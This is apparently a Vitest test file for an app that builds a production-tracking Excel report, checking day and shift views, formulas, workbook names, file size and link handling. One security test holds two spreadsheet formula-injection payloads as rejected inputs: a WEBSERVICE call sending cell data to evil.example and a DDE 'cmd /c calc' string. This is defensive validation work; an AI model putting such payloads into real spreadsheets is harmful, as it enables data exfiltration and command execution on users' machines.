import { describe, expect, it } from "vitest";
import { readFileSync, writeFileSync } from "node:fs";
import { gunzipSync } from "node:zlib";
import JSZip from "jszip";
import { ENG, type TrackInputs } from "./engine";
import { SHIFTS, dayText } from "./days";
import { bookCheckFailed, bookRun, isLink, linkShown, reportBook, reportParts, viewFormula } from "./excelReport";
import { XSheet, xmlCellText, esc, sharedStrings } from "./xlsxSheet";

// The report Excel file (Beda 09-12 13:07: the sheet's file, made by the app). The numbers of every view were checked
// once against the engine in LibreOffice for every day x shift and month pick (0 differences, 0 errors); these tests pin
// what the file holds for the day it opens on, and that the views keep the sheet's own formula.
const fixture = (): TrackInputs =>
  JSON.parse(gunzipSync(readFileSync(new URL("../../tests/fixtures/tracking/inputs-2026-12-09.json.gz", import.meta.url))).toString("utf8"));
const template = () => readFileSync(new URL("../../data/tracking/report-template.xlsx", import.meta.url));

describe("report Excel file", async () => {
  const inp = fixture(), all = ENG.logDays(inp), days = all.slice(0, 2);
  const outs = days.flatMap((day) => SHIFTS.map((s) => ({ day, shift: s.engine, out: ENG.computeAll({ ...inp, rd: day, shift: s.engine }) })));
  const newest = outs[0].out;
  const runs = outs.map((o) => bookRun(o.day, o.shift, o.out));
  const bytes = await reportBook({ template: template(), inp, runs, newest, allDays: all });
  if (process.env.XL_OUT) writeFileSync(process.env.XL_OUT, bytes); // to open it, or check it in LibreOffice
  const zip = await JSZip.loadAsync(bytes);
  const part = async (p: string) => zip.file(p)!.async("string");
  const sst = sharedStrings(await part("xl/sharedStrings.xml"));
  const sheet = async (n: number) => new XSheet(await part(`xl/worksheets/sheet${n}.xml`));
  const valueAt = (s: XSheet, r: number, c: number) => /<v>([\s\S]*?)<\/v>/.exec(s.cell(r, c) ?? "")?.[1];

  it("#785: the report day alone is the same builder over its own runs: only that day stored, no month, the same figures", async () => {
    const one = await JSZip.loadAsync(await reportBook({ template: template(), inp, runs: runs.filter((r) => r.day === days[0]), newest, allDays: all, months: false }));
    const at = async (n: number) => new XSheet(await one.file(`xl/worksheets/sheet${n}.xml`)!.async("string"));
    const sst1 = sharedStrings(await one.file("xl/sharedStrings.xml")!.async("string"));
    const ix = await at(15), lists = await at(16), dr = await at(3);
    const keys = [...ix.rows.keys()].filter((r) => r >= 2).map((r) => xmlCellText(ix.cell(r, 1), sst1)).filter(Boolean);
    expect(keys.length).toBeGreaterThan(0);
    expect(keys.every((k) => k.startsWith("Tue 08-Dec-2026|"))).toBe(true);
    expect([1, 2].map((r) => xmlCellText(lists.cell(r, 2), sst1))).toEqual(["Tue 08-Dec-2026", ""]);
    expect([1, 2].map((r) => xmlCellText(lists.cell(r, 3), sst1))).toEqual(["Month: —", ""]);
    const month = await sheet(3);
    for (const [r, c] of [[14, 3], [12, 1], [20, 5]]) expect(valueAt(dr, r, c)).toBe(valueAt(month, r, c));
  });

  it("checks every day x shift as the sheet's file: a failed check is caught (it goes in the file's name)", () => {
    expect(runs.every((r) => r.checks > 0)).toBe(true);
    expect(bookCheckFailed(runs)).toBe(false);
    expect(bookCheckFailed([{ ...runs[0], failed: 1 }, ...runs.slice(1)])).toBe(true);
  });

  it("opens on the newest recorded day, whole day; the pickers list the month's days", async () => {
    expect(dayText(all[0])).toBe("Tue 08-Dec-2026");
    const dr = await sheet(3), lists = await sheet(16);
    expect(xmlCellText(dr.cell(1, 14), sst)).toBe("Tue 08-Dec-2026");
    expect(xmlCellText(dr.cell(1, 9), sst)).toBe("Shift: Day + Night");
    expect([1, 2].map((r) => xmlCellText(lists.cell(r, 2), sst))).toEqual(["Tue 08-Dec-2026", "Mon 07-Dec-2026"]);
    expect(xmlCellText(lists.cell(1, 3), sst)).toBe("Month: —");
    expect(await part("xl/workbook.xml")).toContain('fullCalcOnLoad="1"');
  });

  it("stores every day x shift block, and the views show the newest day's numbers", async () => {
    const ix = await sheet(15), parts = reportParts(newest);
    const keys = [...ix.rows.keys()].filter((r) => r >= 2).map((r) => xmlCellText(ix.cell(r, 1), sst)).filter(Boolean);
    expect(keys).toContain("Tue 08-Dec-2026|Shift: Day + Night|DR");
    expect(keys).toContain("Mon 07-Dec-2026|Shift: Night|SR");
    expect(keys).toContain("Dec-2026|Shift: Day|DASH");
    expect(keys.filter((k) => k.endsWith("|PC"))).toEqual(["Tue 08-Dec-2026|Shift: Day + Night|PC", "Mon 07-Dec-2026|Shift: Day + Night|PC"]); // whole-day views: first shift only
    // Daily Report C14 = the Cutting x Core Frame figure, a link to its Sources block; the view's formula is in every cell
    const dr = await sheet(3), f = `<f>${esc(viewFormula({ part: "DR", r0: 12, c0: 1, w: 26 }).slice(1))}</f>`;
    expect(dr.cell(12, 1)).toContain(f);
    expect(dr.cell(14, 3)).toContain(f);
    expect(valueAt(dr, 14, 3)).toBe(String(linkShown(String(parts.DR[2][2]))));
    expect(valueAt(dr, 14, 3)).toBe("21 units + 54 pcs");
  });

  it("Details and the plans hold the newest day's values, links to the tabs by name", async () => {
    const det = await sheet(10), tx = await sheet(11), out = newest;
    expect(det.maxRow).toBe(3 + out.det.rows.length);
    expect(xmlCellText(det.cell(5, 2), sst)).toBe("PF01/MO/49333");
    expect(tx.cell(4, 8)).toContain("HYPERLINK(&quot;#Details!B5:L13&quot;,&quot;PF01/MO/49333&quot;)");
    expect(xmlCellText(tx.cell(1, 5), sst)).toBe("Transformers   ·   done up to Tue 08-Dec-2026");
  });

  it("stays light: short formulas over the workbook's names, a link's text and target kept apart in the store (#616)", async () => {
    const wb = await part("xl/workbook.xml");
    for (const n of ["RptValues", "RptLinks", "SearchFor", "ViewDRAt", "ViewDRN", "ViewSRAt", "ViewDASHN"]) expect(wb).toContain(`<definedName name="${n}">`);
    expect(wb).toContain(`<definedName name="RptLinks">'Report Rows'!$AB:$BA</definedName>`);
    let xml = 0, longest = 0;
    for (const name of Object.keys(zip.files).filter((f) => f.endsWith(".xml"))) {
      const x = await part(name);
      xml += x.length;
      for (const m of x.matchAll(/<f>([^<]*)<\/f>/g)) if (/RptValues|SearchFor/.test(m[1])) longest = Math.max(longest, m[1].length);
    }
    expect(longest).toBeLessThan(400); // the views' and search rows' (escaped): a linked view cell was ~1,500, a search row ~700
    expect(xml).toBeLessThan(25e6); // two days: was ~43 MB
    // Daily Report C14's link: its text and its target side by side in the store, the view links them
    const rr = await sheet(14), ix = await sheet(15), parts = reportParts(newest);
    const keys = [...ix.rows.keys()].map((r) => [xmlCellText(ix.cell(r, 1), sst), r] as const);
    const at = Number(/<v>(\d+)<\/v>/.exec(ix.cell(keys.find(([k]) => k === "Tue 08-Dec-2026|Shift: Day + Night|DR")![1], 2)!)![1]);
    expect(xmlCellText(rr.cell(at + 2, 4), sst)).toBe(String(linkShown(String(parts.DR[2][2]))));
    expect(xmlCellText(rr.cell(at + 2, 4 + 26), sst)).toMatch(/^#Sources!B\d+(:[A-Z]+\d+)?$/);
    expect(viewFormula({ part: "DR", r0: 12, c0: 1, w: 26 })).toContain("HYPERLINK(INDEX(RptLinks,ViewDRAt+ROW()-12,COLUMN()),INDEX(RptValues,");
  });

  it("holds no shared formula that reads another sheet: Excel drops them when it repairs the file (#584)", async () => {
    for (const name of Object.keys(zip.files).filter((f) => /^xl\/worksheets\/sheet\d+\.xml$/.test(f))) {
      const xml = await part(name);
      for (const m of xml.matchAll(/<f t="shared"[^>]*>([^<]*)<\/f>/g)) expect(m[1], name).not.toContain("!");
    }
  });

  it("carries no stale notes", async () => {
    expect(Object.keys(zip.files).some((f) => /comments\d+\.xml$|vmlDrawing/.test(f))).toBe(false);
  });

  it("writes every link the engine makes as a link, and no other text as a formula (SEC-12)", () => {
    const links: string[] = [];
    const walk = (v: unknown, depth: number): void => {
      if (typeof v === "string") { if (v.startsWith('=HYPERLINK("#gid=')) links.push(v); }
      else if (Array.isArray(v)) { for (const x of v) walk(x, depth + 1); }
      else if (v && typeof v === "object" && depth < 8) { for (const x of Object.values(v)) walk(x, depth + 1); }
    };
    walk(newest, 0);
    expect(links.length).toBeGreaterThan(100);
    expect(links.filter((l) => !isLink(l))).toEqual([]);
    // a remark typed to look like one stays text
    expect(isLink('=HYPERLINK("#gid=1&range=B5:L9","x")&WEBSERVICE("https://evil.example/?"&A1)')).toBe(false);
    expect(isLink('=HYPERLINK("#gid=1&range=B5:L9","x"),1)+cmd|\' /c calc\'!A1')).toBe(false);
    expect(isLink('=HYPERLINK("#gid=1&range=B5:L9","say ""hi"""&CHAR(10)&"two")')).toBe(true);
    expect(isLink('=HYPERLINK("#gid=1&range=B5:L9",12.5)')).toBe(true);
    expect(linkShown('=HYPERLINK("#gid=1&range=B5:L9","say ""hi"""&CHAR(10)&"two")')).toBe('say "hi"\ntwo');
  });
}, 120_000);
